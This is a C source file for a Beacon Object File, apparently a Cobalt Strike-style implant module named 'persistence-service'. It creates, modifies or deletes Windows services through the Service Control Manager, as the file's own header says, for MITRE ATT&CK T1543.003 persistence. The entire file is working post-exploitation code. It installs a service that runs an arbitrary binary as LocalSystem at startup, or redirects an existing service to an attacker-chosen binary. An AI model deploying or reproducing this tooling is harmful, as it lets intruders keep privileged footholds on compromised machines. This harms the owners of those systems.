#include <windows.h>
#include "beacon.h"

/* DFR imports — ADVAPI32 Service Control Manager functions */
DECLSPEC_IMPORT SC_HANDLE WINAPI ADVAPI32$OpenSCManagerW(LPCWSTR, LPCWSTR, DWORD);
DECLSPEC_IMPORT SC_HANDLE WINAPI ADVAPI32$CreateServiceW(SC_HANDLE, LPCWSTR, LPCWSTR, DWORD, DWORD, DWORD, DWORD, LPCWSTR, LPCWSTR, LPDWORD, LPCWSTR, LPCWSTR, LPCWSTR);
DECLSPEC_IMPORT SC_HANDLE WINAPI ADVAPI32$OpenServiceW(SC_HANDLE, LPCWSTR, DWORD);
DECLSPEC_IMPORT BOOL WINAPI ADVAPI32$DeleteService(SC_HANDLE);
DECLSPEC_IMPORT BOOL WINAPI ADVAPI32$ChangeServiceConfigW(SC_HANDLE, DWORD, DWORD, DWORD, LPCWSTR, LPCWSTR, LPDWORD, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR);
DECLSPEC_IMPORT BOOL WINAPI ADVAPI32$CloseServiceHandle(SC_HANDLE);

/* KERNEL32 for GetLastError */
DECLSPEC_IMPORT DWORD WINAPI KERNEL32$GetLastError(void);

/*
 * persistence-service
 *
 * Windows service persistence via SCM API (MITRE ATT&CK T1543.003).
 * Creates, modifies, or removes a Windows service.
 *
 * Arguments:
 *   action       (int)         — 0 = create, 1 = remove, 2 = modify
 *   serviceName  (wide string) — service name
 *   displayName  (wide string) — display name (create only, ignored for remove/modify)
 *   binaryPath   (wide string) — path to service binary (create/modify)
 *   startType    (int)         — 2 = AUTO_START, 3 = DEMAND_START, 4 = DISABLED
 */
void go(char *args, int len) {
    datap parser;
    int action;
    wchar_t *serviceName = NULL;
    wchar_t *displayName = NULL;
    wchar_t *binaryPath = NULL;
    int startType;
    int serviceNameLen = 0;
    int displayNameLen = 0;
    int binaryPathLen = 0;

    BeaconDataParse(&parser, args, len);
    action      = BeaconDataInt(&parser);
    serviceName = (wchar_t *)BeaconDataExtract(&parser, &serviceNameLen);
    displayName = (wchar_t *)BeaconDataExtract(&parser, &displayNameLen);
    binaryPath  = (wchar_t *)BeaconDataExtract(&parser, &binaryPathLen);
    startType   = BeaconDataInt(&parser);

    if (!serviceName || serviceNameLen <= 2) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Service name is required");
        return;
    }

    if (action == 0) {
        /* ---- CREATE ---- */
        if (!displayName || displayNameLen <= 2) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Display name is required for create action");
            return;
        }
        if (!binaryPath || binaryPathLen <= 2) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Binary path is required for create action");
            return;
        }

        SC_HANDLE hSCManager = ADVAPI32$OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
        if (!hSCManager) {
            DWORD err = KERNEL32$GetLastError();
            BeaconPrintf(CALLBACK_ERROR, "[-] OpenSCManagerW failed: %lu", err);
            if (err == ERROR_ACCESS_DENIED) {
                BeaconPrintf(CALLBACK_ERROR, "    Requires administrator privileges");
            }
            return;
        }

        SC_HANDLE hService = ADVAPI32$CreateServiceW(
            hSCManager,
            serviceName,
            displayName,
            SERVICE_ALL_ACCESS,
            SERVICE_WIN32_OWN_PROCESS,
            (DWORD)startType,
            SERVICE_ERROR_NORMAL,
            binaryPath,
            NULL,   /* load order group */
            NULL,   /* tag id */
            NULL,   /* dependencies */
            NULL,   /* service start name (LocalSystem) */
            NULL    /* password */
        );

        if (!hService) {
            DWORD err = KERNEL32$GetLastError();
            BeaconPrintf(CALLBACK_ERROR, "[-] CreateServiceW failed: %lu", err);
            if (err == ERROR_SERVICE_EXISTS) {
                BeaconPrintf(CALLBACK_ERROR, "    Service already exists — use action 2 (modify) instead");
            } else if (err == ERROR_ACCESS_DENIED) {
                BeaconPrintf(CALLBACK_ERROR, "    Access denied — requires administrator privileges");
            }
            ADVAPI32$CloseServiceHandle(hSCManager);
            return;
        }

        BeaconPrintf(CALLBACK_OUTPUT, "[+] Service created successfully");
        BeaconPrintf(CALLBACK_OUTPUT, "    Name:    %S", serviceName);
        BeaconPrintf(CALLBACK_OUTPUT, "    Display: %S", displayName);
        BeaconPrintf(CALLBACK_OUTPUT, "    Binary:  %S", binaryPath);
        BeaconPrintf(CALLBACK_OUTPUT, "    Start:   %d", startType);

        ADVAPI32$CloseServiceHandle(hService);
        ADVAPI32$CloseServiceHandle(hSCManager);

    } else if (action == 1) {
        /* ---- REMOVE ---- */
        SC_HANDLE hSCManager = ADVAPI32$OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
        if (!hSCManager) {
            DWORD err = KERNEL32$GetLastError();
            BeaconPrintf(CALLBACK_ERROR, "[-] OpenSCManagerW failed: %lu", err);
            return;
        }

        SC_HANDLE hService = ADVAPI32$OpenServiceW(hSCManager, serviceName, DELETE);
        if (!hService) {
            DWORD err = KERNEL32$GetLastError();
            BeaconPrintf(CALLBACK_ERROR, "[-] OpenServiceW failed: %lu", err);
            if (err == ERROR_SERVICE_DOES_NOT_EXIST) {
                BeaconPrintf(CALLBACK_ERROR, "    Service does not exist");
            } else if (err == ERROR_ACCESS_DENIED) {
                BeaconPrintf(CALLBACK_ERROR, "    Access denied — requires administrator privileges");
            }
            ADVAPI32$CloseServiceHandle(hSCManager);
            return;
        }

        if (!ADVAPI32$DeleteService(hService)) {
            DWORD err = KERNEL32$GetLastError();
            BeaconPrintf(CALLBACK_ERROR, "[-] DeleteService failed: %lu", err);
            if (err == ERROR_SERVICE_MARKED_FOR_DELETE) {
                BeaconPrintf(CALLBACK_ERROR, "    Service is already marked for deletion");
            }
            ADVAPI32$CloseServiceHandle(hService);
            ADVAPI32$CloseServiceHandle(hSCManager);
            return;
        }

        BeaconPrintf(CALLBACK_OUTPUT, "[+] Service deleted successfully");
        BeaconPrintf(CALLBACK_OUTPUT, "    Name: %S", serviceName);

        ADVAPI32$CloseServiceHandle(hService);
        ADVAPI32$CloseServiceHandle(hSCManager);

    } else if (action == 2) {
        /* ---- MODIFY ---- */
        if (!binaryPath || binaryPathLen <= 2) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Binary path is required for modify action");
            return;
        }

        SC_HANDLE hSCManager = ADVAPI32$OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
        if (!hSCManager) {
            DWORD err = KERNEL32$GetLastError();
            BeaconPrintf(CALLBACK_ERROR, "[-] OpenSCManagerW failed: %lu", err);
            return;
        }

        SC_HANDLE hService = ADVAPI32$OpenServiceW(hSCManager, serviceName, SERVICE_CHANGE_CONFIG);
        if (!hService) {
            DWORD err = KERNEL32$GetLastError();
            BeaconPrintf(CALLBACK_ERROR, "[-] OpenServiceW failed: %lu", err);
            if (err == ERROR_SERVICE_DOES_NOT_EXIST) {
                BeaconPrintf(CALLBACK_ERROR, "    Service does not exist");
            } else if (err == ERROR_ACCESS_DENIED) {
                BeaconPrintf(CALLBACK_ERROR, "    Access denied — requires administrator privileges");
            }
            ADVAPI32$CloseServiceHandle(hSCManager);
            return;
        }

        if (!ADVAPI32$ChangeServiceConfigW(
            hService,
            SERVICE_NO_CHANGE,          /* service type */
            (DWORD)startType,           /* start type */
            SERVICE_NO_CHANGE,          /* error control */
            binaryPath,                 /* binary path */
            NULL,                       /* load order group */
            NULL,                       /* tag id */
            NULL,                       /* dependencies */
            NULL,                       /* service start name */
            NULL,                       /* password */
            NULL                        /* display name */
        )) {
            DWORD err = KERNEL32$GetLastError();
            BeaconPrintf(CALLBACK_ERROR, "[-] ChangeServiceConfigW failed: %lu", err);
            ADVAPI32$CloseServiceHandle(hService);
            ADVAPI32$CloseServiceHandle(hSCManager);
            return;
        }

        BeaconPrintf(CALLBACK_OUTPUT, "[+] Service modified successfully");
        BeaconPrintf(CALLBACK_OUTPUT, "    Name:   %S", serviceName);
        BeaconPrintf(CALLBACK_OUTPUT, "    Binary: %S", binaryPath);
        BeaconPrintf(CALLBACK_OUTPUT, "    Start:  %d", startType);

        ADVAPI32$CloseServiceHandle(hService);
        ADVAPI32$CloseServiceHandle(hSCManager);

    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid action: %d (use 0=create, 1=remove, 2=modify)", action);
    }
}
